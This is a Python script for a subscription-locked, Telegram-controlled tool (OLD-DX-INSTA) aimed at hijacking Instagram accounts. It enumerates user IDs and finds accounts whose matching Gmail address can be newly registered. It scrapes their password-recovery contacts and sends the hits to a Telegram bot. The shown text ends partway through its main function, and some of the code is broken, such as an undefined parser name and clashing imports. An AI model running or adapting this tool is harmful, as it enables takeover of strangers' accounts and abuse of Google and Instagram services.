import datetime
import sys
from datetime import datetime, timezone

import os
from datetime import datetime, timezone

EXPIRY = datetime(2027, 12, 25, 23, 59, 59, tzinfo=timezone.utc)

if datetime.now(timezone.utc) >= EXPIRY:
    print("خلص اشتراكك روح فعل @ccxeoc")
    os._exit(1)















import sys
import subprocess
try:
    import h2
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "h2"])
    import h2
import os
import time
import signal
import datetime
from datetime import date
try:
    from rich.console import Console
    import requests
    from requests import get
except:
    os.system("pip install requests")
    import requests
    from requests import get
try:
    from user_agent import generate_user_agent
except:
    os.system("pip install user_agent")
    from user_agent import generate_user_agent
try:
    import re
    import httpx
    import user_agent
except:
    os.system("pip install httpx httpx[http2] user_agent")
    import httpx
    import user_agent

try:
    import requests
    import time
    import random
    import faker
    import uuid
    import threading
    import time
except ImportError:
    os.system("pip install requests")
    os.system("pip install faker")

import requests
import time
from user_agent import generate_user_agent
import random
import faker
from faker import Faker
import uuid
from threading import Thread
import webbrowser
try:
    from hashlib import md5
except:
    os.system("pip install hashlib")
    from hashlib import md5
try:
    from random import randrange, choice
except:
    os.system("pip install random")
    from random import randrange, choice
import os
from random import randrange

try:
    import requests
except:
    os.system("pip install requests")
    import requests
try:
    from user_agent import generate_user_agent
except:
    os.system("pip install user_agent")
    from user_agent import generate_user_agent

try:
    from hashlib import md5
except:
    os.system("pip install hashlib")
    from hashlib import md5
try:
    from random import choice
except:
    os.system("pip install random")
    from random import choice
try:
    from concurrent.futures import ThreadPoolExecutor
except:
    os.system("pip install concurrent.futures")
from concurrent.futures import ThreadPoolExecutor

from requests import post as pp
from user_agent import generate_user_agent as gg
from random import choice as cc
from random import randrange as rr
import re
import json
import base64
import string
import logging

from typing import Optional, Set, Dict, Any
from rich import box

# ═══════════════════════════════════════════════════════════
#              إعدادات البوت و الأداة
# ═══════════════════════════════════════════════════════════
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
TOOL_NAME = "OLD-DX-INSTA"

# متغيرات التحكم العامة
TOOL_RUNNING = True
TOOL_STOPPED_BY = None
LAST_UPDATE_ID = 0
ACTIVE_USERS = {}
TOOLS_LIST = [TOOL_NAME]

# ═══════════════════════════════════════════════════════════
#              لوحة المفاتيح
# ═══════════════════════════════════════════════════════════
CONTROL_KEYBOARD = {
    "inline_keyboard": [
        [
            {"text": "🛑 إيقاف الأداة", "callback_data": "stop_tool"},
            {"text": "▶️ استمرار", "callback_data": "continue_tool"}
        ],
        [
            {"text": "📋 قائمة الأدوات", "callback_data": "list_tools"},
            {"text": "👥 المستخدمون", "callback_data": "list_users"}
        ],
        [
            {"text": "📊 حالة الأداة", "callback_data": "tool_status"}
        ]
    ]
}

# ═══════════════════════════════════════════════════════════
#              دوال الإرسال
# ═══════════════════════════════════════════════════════════
def send_message(chat_id, text, reply_markup=None):
    try:
        data = {"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
        if reply_markup:
            data["reply_markup"] = json.dumps(reply_markup)
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json=data, timeout=10)
        return True
    except:
        return False

def edit_message(chat_id, message_id, text, reply_markup=None):
    try:
        data = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
        if reply_markup:
            data["reply_markup"] = json.dumps(reply_markup)
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText", json=data, timeout=10)
    except:
        pass

def answer_callback(callback_id, text, show_alert=False):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery",
            json={"callback_query_id": callback_id, "text": text, "show_alert": show_alert}, timeout=10)
    except:
        pass

# ═══════════════════════════════════════════════════════════
#              بناء الرسائل
# ═══════════════════════════════════════════════════════════
def build_tools_list():
    text = f"📋 <b>قائمة الأدوات المتوفرة</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    for i, tool in enumerate(TOOLS_LIST, 1):
        status = "🟢 تعمل" if TOOL_RUNNING else "🔴 متوقفة"
        text += f"{i}. <b>{tool}</b> — {status}\n"
    text += f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    return text

def build_users_list():
    if not ACTIVE_USERS:
        return "👥 <b>لا يوجد مستخدمون نشطون حالياً</b>"
    text = f"👥 <b>المستخدمون النشطون في {TOOL_NAME}</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    for i, (chat_id, info) in enumerate(ACTIVE_USERS.items(), 1):
        text += f"{i}. 👤 <b>{info.get('name', 'غير معروف')}</b>\n"
        text += f"   🆔 <code>{chat_id}</code>\n"
        text += f"   📛 @{info.get('username', 'لا يوجد')}\n"
        text += f"   🕐 {info.get('joined', '')}\n\n"
    text += f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n📊 الإجمالي : {len(ACTIVE_USERS)} مستخدم"
    return text

def build_status_message():
    status = "🟢 تعمل بشكل طبيعي" if TOOL_RUNNING else "🔴 متوقفة"
    stopped_by = f"\n⛔ أوقفها : @{TOOL_STOPPED_BY}" if TOOL_STOPPED_BY else ""
    return f"""📊 <b>حالة الأداة {TOOL_NAME}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
⚙️ الحالة : {status}{stopped_by}
👥 المستخدمون النشطون : {len(ACTIVE_USERS)}
📋 الأدوات المتوفرة : {len(TOOLS_LIST)}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"""

# ═══════════════════════════════════════════════════════════
#              مستمع البوت
# ═══════════════════════════════════════════════════════════
def bot_listener():
    global LAST_UPDATE_ID, TOOL_RUNNING, TOOL_STOPPED_BY

    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
            params = {"offset": LAST_UPDATE_ID + 1, "timeout": 30}
            response = requests.get(url, params=params, timeout=35)
            data = response.json()

            if data.get("ok") and data.get("result"):
                for update in data["result"]:
                    LAST_UPDATE_ID = update["update_id"]

                    # ──── الرسائل النصية ────
                    if "message" in update:
                        msg = update["message"]
                        chat_id = msg["chat"]["id"]
                        from_user = msg.get("from", {})

                        user_name = from_user.get("first_name", "")
                        if from_user.get("last_name"):
                            user_name += " " + from_user["last_name"]

                        # تسجيل المستخدم
                        if chat_id not in ACTIVE_USERS:
                            ACTIVE_USERS[chat_id] = {
                                "name": user_name or "غير معروف",
                                "username": from_user.get("username", "لا يوجد"),
                                "id": str(chat_id),
                                "joined": datetime.datetime.now().strftime("%Y-%m-%d %H:%M")
                            }

                        if "text" in msg:
                            text = msg["text"].strip()

                            if text == "/start":
                                welcome = f"""🎯 <b>مرحباً بك في {TOOL_NAME}</b>

✅ الأداة جاهزة للعمل
🔔 سيتم إرسال إشعار لك عند دخول أي مستخدم جديد

<b>الأوامر :</b>
/status - حالة الأداة
/tools - قائمة الأدوات
/users - المستخدمون النشطون"""
                                send_message(chat_id, welcome, CONTROL_KEYBOARD)

                            elif text == "/status":
                                send_message(chat_id, build_status_message(), CONTROL_KEYBOARD)

                            elif text == "/tools":
                                send_message(chat_id, build_tools_list(), CONTROL_KEYBOARD)

                            elif text == "/users":
                                send_message(chat_id, build_users_list(), CONTROL_KEYBOARD)

                    # ──── الأزرار ────
                    elif "callback_query" in update:
                        callback = update["callback_query"]
                        callback_id = callback["id"]
                        chat_id = callback["message"]["chat"]["id"]
                        message_id = callback["message"]["message_id"]
                        cb_data = callback["data"]
                        from_user = callback.get("from", {})
                        user_name = from_user.get("first_name", "مستخدم")
                        user_username = from_user.get("username", "لا يوجد")

                        # 🛑 إيقاف الأداة
                        if cb_data == "stop_tool":
                            TOOL_RUNNING = False
                            TOOL_STOPPED_BY = user_username
                            answer_callback(callback_id, "🛑 تم إيقاف الأداة بنجاح", show_alert=True)
                            stop_text = f"""🛑 <b>تم إيقاف الأداة {TOOL_NAME}</b>

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
⛔ الأداة متوقفة الآن عن العمل
👤 أوقفها : {user_name} (@{user_username})
🕐 الوقت : {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

لإعادة التشغيل اضغط على زر <b>▶️ استمرار</b>"""
                            edit_message(chat_id, message_id, stop_text, CONTROL_KEYBOARD)

                        # ▶️ استمرار الأداة
                        elif cb_data == "continue_tool":
                            TOOL_RUNNING = True
                            TOOL_STOPPED_BY = None
                            answer_callback(callback_id, "▶️ تم استمرار الأداة بنجاح", show_alert=True)
                            continue_text = f"""▶️ <b>تم استمرار الأداة {TOOL_NAME}</b>

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
✅ الأداة تعمل الآن بشكل طبيعي
👤 شغّلها : {user_name} (@{user_username})
🕐 الوقت : {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

الأداة تستأنف الصيد الآن 🚀"""
                            edit_message(chat_id, message_id, continue_text, CONTROL_KEYBOARD)

                        # 📋 قائمة الأدوات
                        elif cb_data == "list_tools":
                            answer_callback(callback_id, "📋 جاري التحميل...")
                            send_message(chat_id, build_tools_list(), CONTROL_KEYBOARD)

                        # 👥 المستخدمون
                        elif cb_data == "list_users":
                            answer_callback(callback_id, "👥 جاري التحميل...")
                            send_message(chat_id, build_users_list(), CONTROL_KEYBOARD)

                        # 📊 حالة الأداة
                        elif cb_data == "tool_status":
                            answer_callback(callback_id, "📊 جاري التحديث...")
                            send_message(chat_id, build_status_message(), CONTROL_KEYBOARD)

        except Exception as e:
            time.sleep(3)
            continue

        time.sleep(1)

def start_bot_listener():
    Thread(target=bot_listener, daemon=True).start()

# ═══════════════════════════════════════════════════════════
#              الأصناف الأصلية (بدون أي تعديل على منطق الصيد)
# ═══════════════════════════════════════════════════════════
class Colors:
    O = '\x1b[38;5;208m'
    R = '\033[1;31m'
    X = '\033[1;33m'
    F = '\033[2;32m'
    C = "\033[1;97m"
    B = '\033[2;36m'
    K = '\033[2;35m'
    C1 = '\033[2;35m'
    B2 = '\033[2;36m'
    Rn = "\033[0m"
    BLUE = '\033[94m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    CYAN = '\033[96m'
    MAGENTA = '\033[95m'


class GoogleTLManager:
    def __init__(self):
        self.tl_file = 'tl.txt'
        self.yy = 'azertyuiopmlkjhgfdsqwxcvbn'

    def _generate_random_string(self, min_len: int, max_len: int) -> str:
        return ''.join(cc(self.yy) for _ in range(rr(min_len, max_len)))

    def fetch_new_tl(self) -> Optional[str]:
        try:
            n1 = self._generate_random_string(6, 9)
            n2 = self._generate_random_string(3, 9)
            host = self._generate_random_string(15, 30)

            he3 = {
                "accept": "*/*",
                "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                "google-accounts-xsrf": "1",
                "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
                "sec-ch-ua-arch": '""',
                "sec-ch-ua-bitness": '""',
                "sec-ch-ua-full-version": '"116.0.5845.72"',
                "sec-ch-ua-full-version-list": '"Not)A;Brand";v="24.0.0.0", "Chromium";v="116.0.5845.72"',
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-model": '"ANY-LX2"',
                "sec-ch-ua-platform": '"Android"',
                "sec-ch-ua-platform-version": '"13.0.0"',
                "sec-ch-ua-wow64": "?0",
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
                "x-chrome-connected": "source=Chrome,eligible_for_consistency=true",
                "x-client-data": "CJjbygE=",
                "x-same-domain": "1",
                "Referrer-Policy": "strict-origin-when-cross-origin",
                'user-agent': str(gg()),
            }

            session = requests.Session()
            res1 = session.get('https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', headers=he3)
            match = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text)
            if not match:
                return None
            tok = match.group(2)

            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
                'user-agent': gg(),
            }
            data = {
                'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
            }

            response = pp(
                'https://accounts.google.com/_/signup/validatepersonaldetails',
                cookies=cookies,
                headers=headers,
                data=data,
            )
            tl = str(response.text).split('",null,"')[1].split('"')[0]
            host = response.cookies.get_dict()['__Host-GAPS']

            try:
                os.remove(self.tl_file)
            except:
                pass
            with open(self.tl_file, 'a') as f:
                f.write(tl + '//' + host + '\n')
            return f'{tl}//{host}'
        except Exception as e:
            logging.error(f"TL Fetch Error: {e}")
            return None

    def get_valid_tl(self) -> str:
        try:
            with open(self.tl_file, 'r') as f:
                content = f.read().splitlines()[0]
                if content:
                    return content
        except:
            pass
        return self.fetch_new_tl() or ""


class GmailChecker:
    def __init__(self):
        self.tl_manager = GoogleTLManager()

    def check(self, email: str) -> str:
        if '@' in email:
            email = str(email).split('@')[0]
        try:
            try:
                o = open('tl.txt', 'r').read().splitlines()[0]
            except:
                self.tl_manager.fetch_new_tl()
                o = open('tl.txt', 'r').read().splitlines()[0]

            tl, host = o.split('//')
            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={tl}',
                'user-agent': gg(),
            }
            params = {'TL': tl}
            data = f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'

            response = pp(
                'https://accounts.google.com/_/signup/usernameavailability',
                params=params,
                cookies=cookies,
                headers=headers,
                data=data,
            )

            if '"gf.uar",1' in str(response.text):
                return 'good'
            elif '"er",null,null,null,null,400' in str(response.text):
                self.tl_manager.fetch_new_tl()
                return self.check(email)
            else:
                return 'bad'
        except:
            return self.check(email)


class InstagramScraper:
    def generate_android_ua() -> str:
        devices = [
            {"brand": "samsung", "model": "SM-G973F", "device": "beyond1", "board": "exynos9820", "cpu": "exynos9820"},
            {"brand": "samsung", "model": "SM-A536B", "device": "a53x", "board": "s5e8825", "cpu": "exynos1280"},
            {"brand": "samsung", "model": "SM-S918B", "device": "dm1q", "board": "kalama", "cpu": "qcom"},
            {"brand": "Google", "model": "Pixel 6", "device": "zead", "board": "zead", "cpu": "gs101"},
            {"brand": "Google", "model": "Pixel 7", "device": "panther", "board": "panther", "cpu": "gs201"},
            {"brand": "Xiaomi", "model": "M2102J20SG", "device": "ares", "board": "mt6893", "cpu": "mtk"},
            {"brand": "Xiaomi", "model": "Redmi Note 10", "device": "sweet", "board": "sm6150", "cpu": "qcom"},
            {"brand": "OnePlus", "model": "ONEPLUS A6003", "device": "OnePlus6", "board": "sdm845", "cpu": "qcom"},
            {"brand": "OPPO", "model": "CPH2371", "device": "OP4F1F", "board": "mt6893", "cpu": "mtk"},
            {"brand": "HUAWEI", "model": "ELE-L29", "device": "HWELE", "board": "kirin980", "cpu": "hisilicon"},
        ]
        device = random.choice(devices)
        android_version = random.choice(["10", "11", "12", "13", "14"])
        api_level = {"10": "29", "11": "30", "12": "31", "13": "33", "14": "34"}[android_version]
        dpi = random.choice(["320", "360", "394", "411", "420", "440", "450", "480"])
        width = random.choice(["720", "1080", "1440"])
        height = random.choice(["1520", "1600", "2280", "2340", "2400", "2560", "3200"])
        instagram_ver = f"{random.randint(280, 340)}.0.0.{random.randint(10, 40)}.{random.randint(80, 150)}"
        locale = random.choice(["en_US", "en_GB", "ar_SA"])
        random_num = random.randint(300000000, 400000000)

        return (f"Instagram {instagram_ver} Android ({api_level}/{android_version}; "
                f"{dpi}dpi; {width}x{height}; {device['brand']}; {device['model']}; "
                f"{device['device']}; {device['board']}; {locale}; {random_num})")

    def get_rest(user: str) -> str:
        try:
            android_ua = InstagramScraper.generate_android_ua()
            ig_did = str(uuid.uuid4()).upper()
            mid = base64.b64encode(uuid.uuid4().bytes).decode()[:32]

            headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.instagram.com',
                'priority': 'u=1, i',
                'referer': 'https://www.instagram.com/accounts/password/reset/?source=fxcal',
                'sec-ch-prefers-color-scheme': 'dark',
                'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
                'sec-ch-ua-full-version-list': '"Chromium";v="148.0.7778.168", "Google Chrome";v="148.0.7778.168", "Not/A)Brand";v="99.0.0.0"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-model': '""',
                'sec-ch-ua-platform': '"Windows"',
                'sec-ch-ua-platform-version': '"19.0.0"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15',
                'x-asbd-id': '359341',
                'x-csrftoken': 'missing',
                'x-ig-app-id': '936619743392459',
                'x-ig-max-touch-points': '0',
                'x-ig-www-claim': 'hmac.AR3AqgCGaNYKiaGD2p6t-h92EOVCVTLghiUNPQi3RzQ-KVuI',
                'x-instagram-ajax': '1039957696',
                'x-requested-with': 'XMLHttpRequest',
            }

            r = httpx.Client(http2=True, headers=headers, timeout=20).post(
                "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                data={
                    "email_or_username": user,
                    'flow': 'fxcal',
                    'jazoest': '22680',
                }
            ).text

            try:
                data = json.loads(r)
                if "message" in data:
                    email_match = re.search(r'check\s+([^\s]+?)\s+for a link', data["message"])
                    if email_match:
                        return email_match.group(1)
                    else:
                        return "No Rest"
                elif "contact_point" in data:
                    return data["contact_point"]
                else:
                    return "No Rest"
            except:
                return "No Rest"

            return "No Rest"
        except:
            return "No Rest"

    def get_info(username: str, year: str, jj: str = "gmail.com") -> str:
        try:
            url = f'https://www.instagram.com/{username}/'
            username = url.strip('/').split('/')[-1]
            response = requests.get(url)
            soup = ARAS(response.text, 'html.parser')
            meta_description = soup.find('meta', attrs={'name': 'description'})
            name_tag = soup.find('meta', property='og:title')

            if meta_description and name_tag:
                content = meta_description.get('content').replace(',', '')
                parts = content.split()

                posts = parts[4]
                followers = parts[0]
                following = parts[2]

                name = name_tag['content'].split('(@')[0].strip()
                msg = f'''

╔   ─────━ ░ {TOOL_NAME} ░ ━─────   ╗
 ⌦ [ Gmail ]
     ✺ 𝚗𝚊𝚖𝚎 : {name}
     ✺ username : @{username}
     ✺ 𝙴𝚖𝚊𝚒𝚕 {username}@{jj}
     ✺ 𝚏𝚘𝚕𝚕𝚘𝚠𝚎𝚛𝚜 : {followers}
     ✺ 𝚏𝚘𝚕𝚕𝚘𝚠𝚒𝚗𝚐 : {following}
     ✺ 𝚙𝚘𝚜𝚝𝚜 : {posts}
     ✺ Date Account : {year}
     ✺ 𝗨𝗥𝗟: https://www.instagram.com/{username}/
     ✺ 𝚛𝚎𝚜𝚝 : {InstagramScraper.get_rest(username)}
 ◢─────━ ░ {TOOL_NAME} ░━──────◣
    '''
                return msg
            else:
                return f'''
╔   ─────━ ░ {TOOL_NAME} ░ ━─────   ╗
 ⌦ [ Gmail ]
     ✺ username : @{username}
     ✺ 𝙴𝚖𝚊𝚒𝚕 {username}@{jj}
     ✺ 𝗨𝗥𝗟: https://www.instagram.com/{username}/
     ✺ 𝚛𝚎𝚜𝚝 : {InstagramScraper.get_rest(username)}
 ◢─────━ ░ {TOOL_NAME} ░━──────◣
        '''
        except:
            return f'''
╔   ─────━ ░ {TOOL_NAME} ░ ━─────   ╗
 ⌦ [ Gmail ]
     ✺ username : @{username}
     ✺ 𝙴𝚖𝚊𝚒𝚕 {username}@{jj}
     ✺ 𝗨𝗥𝗟: https://www.instagram.com/{username}/
     ✺ 𝚛𝚎𝚜𝚝 : {InstagramScraper.get_rest(username)}
 ◢─────━ ░ {TOOL_NAME} ░━──────◣
        '''


class TelegramNotifier:
    def __init__(self, token: str, chat_id: str):
        self.token = token
        self.chat_id = chat_id

    def send(self, text: str) -> bool:
        def _send():
            try:
                requests.get(f"https://api.telegram.org/bot{self.token}/sendMessage?chat_id={self.chat_id}&text={text}", timeout=3)
            except:
                pass
        Thread(target=_send).start()
        return True


class AccountValidator:
    def __init__(self, token: str, chat_id: str, year: str):
        self.telegram = TelegramNotifier(token, chat_id)
        self.gmail_checker = GmailChecker()
        self.year = year
        self.lock = threading.Lock()
        self.current_email = ""

    def display_status(self, current_email: str = ""):
        self.current_email = current_email
        os.system('clear' if os.name == 'posix' else 'cls')
        print(f"""
{Colors.C}============================================
  {TOOL_NAME}
============================================
  {Colors.X}[+] Email          : {current_email}
--------------------------------------------
{Colors.C}============================================
""")

    def process_email(self, email: str):
        try:
            csrftoken = md5(str(time.time()).encode()).hexdigest()
            android_ua = InstagramScraper.generate_android_ua()
            ua = generate_user_agent()
            pp_choice = choice('00')

            self.display_status(email)

            if pp_choice == '0':
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en-US,en;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://www.instagram.com',
                    'referer': 'https://www.instagram.com/accounts/signup/email/',
                    'user-agent': ua,
                    'x-csrftoken': csrftoken
                }
                client = httpx.Client(http2=True, timeout=10, limits=httpx.Limits(max_connections=100))
                response = client.post(
                    "https://i.instagram.com/api/v1/users/check_email/",
                    data=f"email={email}",
                    headers={'User-Agent': android_ua, 'content-type': "application/x-www-form-urlencoded; charset=UTF-8"}
                )
                client.close()
                if 'email_is_taken' in str(response.text):
                    self.handle_valid_email(email)
            elif pp_choice == '1':
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en-US,en;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://www.instagram.com',
                    'referer': 'https://www.instagram.com/?lang=en-US&hl=en-gb',
                    'user-agent': ua,
                    'x-csrftoken': csrftoken,
                }
                data = {'username': email.split('@')[0]}
                response = requests.post('https://www.instagram.com/api/v1/web/accounts/login/ajax/', headers=headers, data=data, timeout=10).text
                if '"user":true' in response:
                    self.handle_valid_email(email)

        except:
            pass

    def handle_valid_email(self, email: str):
        try:
            if 'good' == self.gmail_checker.check(email):
                username, jj = email.split('@')

                if os.path.exists("tl.txt"):
                    os.remove("tl.txt")

                msg = InstagramScraper.get_info(username, self.year, jj)

                with open('hits1.txt', 'a', encoding='utf-8') as ff:
                    ff.write(f'{msg}\n')

                self.telegram.send(msg)
        except:
            pass


def check_posts(username):
    lsd = ''.join(random.choices(string.ascii_letters + string.digits, k=14))
    csrf = ''.join(random.choices(string.ascii_letters + string.digits, k=32))
    ua = f"Mozilla/5.0 (iPhone; CPU iPhone OS {random.choice(['15','16','17'])}_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1"

    try:
        response = requests.post(
            "https://www.instagram.com/graphql/query",
            data={
                'fb_dtsg': "NAfzcVDsX_ZChGDcPRGn9WjkLIul8eVQliYiOc5lhn1SkLXoT4oaEkg:17843683195144578:1788337604",
                'lsd': lsd,
                'variables': json.dumps({
                    "data": {"count": 12},
                    "username": username,
                    "__relay_internal__pv__PolarisMultiCaptionCarouselEnabledrelayprovider": True,
                    "__relay_internal__pv__PolarisShortDramaEnabledrelayprovider": False,
                    "__relay_internal__pv__PolarisReelsRecroDebugOverlayEnabledrelayprovider": False
                }),
                'doc_id': "28534843459473863"
            },
            headers={
                'User-Agent': ua,
                'x-ig-app-id': '1217981644879628',
                'x-fb-lsd': lsd,
                'x-csrftoken': csrf,
                'x-fb-friendly-name': 'PolarisProfilePostsQuery',
                'origin': 'https://www.instagram.com',
                'referer': 'https://www.instagram.com/',
                'accept-language': 'en-US,en;q=0.9'
            },
            timeout=10
        )

        data = response.json()

        if 'errors' in data:
            return False

        posts = data.get('data', {}).get('xdt_api__v1__feed__user_timeline_graphql_connection', {}).get('edges', [])

        if posts:
            return True
        return False

    except:
        return False


class UserCollector:
    def __init__(self, validator: AccountValidator, uid1: int, uid2: int, require_posts: bool = False):
        self.validator = validator
        self.uid1 = uid1
        self.uid2 = uid2
        self.require_posts = require_posts
        self.ids_set = set()
        self.found_usernames = set()

    def _rand_id(self) -> str:
        while True:
            Id = str(random.randrange(self.uid1, self.uid2))
            if Id not in self.ids_set:
                self.ids_set.add(Id)
                return Id

    def start(self, num_threads: int = 50):
        def worker():
            while True:
                if not TOOL_RUNNING:
                    time.sleep(2)
                    continue

                try:
                    rnd = str(random.randint(150, 999))
                    user_agent_str = (
                        "Instagram 311.0.0.32.118 Android ("
                        + random.choice(["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"])
                        + "; "
                        + str(random.randint(100, 1300))
                        + "dpi; "
                        + str(random.randint(200, 2000))
                        + "x"
                        + str(random.randint(200, 2000))
                        + "; "
                        + random.choice(["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME", "INFINIX"])
                        + "; SM-T"
                        + rnd
                        + "; SM-T"
                        + rnd
                        + "; qcom; en_US; 545986"
                        + str(random.randint(111, 999))
                        + ")"
                    )

                    Id = self._rand_id()
                    lsd = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32))

                    headers = {
                        'accept': '*/*',
                        'accept-language': 'en,en-US;q=0.9',
                        'content-type': 'application/x-www-form-urlencoded',
                        'dnt': '1',
                        'origin': 'https://www.instagram.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.instagram.com/cristiano/following/',
                        'user-agent': user_agent_str,
                        'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
                        'x-fb-lsd': lsd,
                    }

                    data = {
                        'lsd': lsd,
                        'fb_api_caller_class': 'RelayModern',
                        'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                       "variables": json.dumps({"id": int(Id), "render_surface": "PROFILE"}),
                        'server_timestamps': 'true',
                        'doc_id': '7663723823674585',
                    }

                    response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
                    resp_json = response.json()

                    user_data = resp_json.get('data', {}).get('user', {})
                    if not user_data:
                        continue

                    username = user_data.get('username', '')
                    follower_count = user_data.get('follower_count', 0)
                    is_private = user_data.get('is_private', True)

                    if (not username or username in self.found_usernames or
                        any(x in username for x in ["_"]) or len(username) < 9 or
                        is_private or follower_count > 60):
                        continue

                    self.found_usernames.add(username)

                    if self.require_posts:
                        if not check_posts(username):
                            continue

                    email = f'{username}@gmail.com'
                    self.validator.process_email(email)

                except:
                    continue

        for _ in range(num_threads):
            Thread(target=worker).start()


# ═══════════════════════════════════════════════════════════
#              الدالة الرئيسية
# ═══════════════════════════════════════════════════════════
def main():
    console = Console()

    start_bot_listener()
    time.sleep(1)

    os.system('clear' if os.name == 'posix' else 'cls')

 


    print(f"""
{Colors.B}╔══════════════════════════════════════════╗
║  {Colors.YELLOW}اختر سنة الصيد :{Colors.C}                       ║
╠══════════════════════════════════════════╣
║  {Colors.F}1{Colors.C} - 2012    {Colors.F}2{Colors.C} - 2013    {Colors.F}3{Colors.C} - 2014      ║
║  {Colors.F}4{Colors.C} - 2015    {Colors.F}5{Colors.C} - 2016    {Colors.F}6{Colors.C} - 2017      ║
║  {Colors.F}7{Colors.C} - 2018    {Colors.F}8{Colors.C} - 2019    {Colors.F}9{Colors.C} - 2020      ║
╚══════════════════════════════════════════╝{Colors.Rn}
""")

    ch = console.input(f"\n{Colors.B}>> {Colors.Rn}")
    while ch not in ["1", "2", "3", "4", "5", "6", "7", "8", "9"]:
        console.print(f"{Colors.R}❌ اختيار خاطئ!{Colors.Rn}")
        ch = console.input(f"{Colors.B}>> {Colors.Rn}")

    os.system('clear' if os.name == 'posix' else 'cls')
